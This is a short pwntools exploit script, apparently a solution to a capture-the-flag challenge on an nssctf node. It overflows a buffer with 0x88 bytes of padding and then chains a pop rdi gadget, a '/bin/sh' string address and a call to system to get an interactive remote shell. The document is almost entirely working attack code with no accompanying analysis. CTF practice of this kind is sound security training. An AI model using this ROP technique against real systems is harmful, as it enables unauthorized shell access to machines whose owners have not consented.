from pwn import *
context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '29841')

# gift	.text	00000000004006E8	0000001B	00000018		R	.	.	.	.	.	B	.	.	.

pop_rdi=0x04007d3
sys_addr=0x04006FB
sh_addr=0x040080d
payload=b'a'*0x88+p64(pop_rdi)+p64(sh_addr)+p64(sys_addr)

#gdb.attach(p)
#pause()
p.recvuntil(b'ready for your answer:\n')
p.sendline(payload)
p.interactive()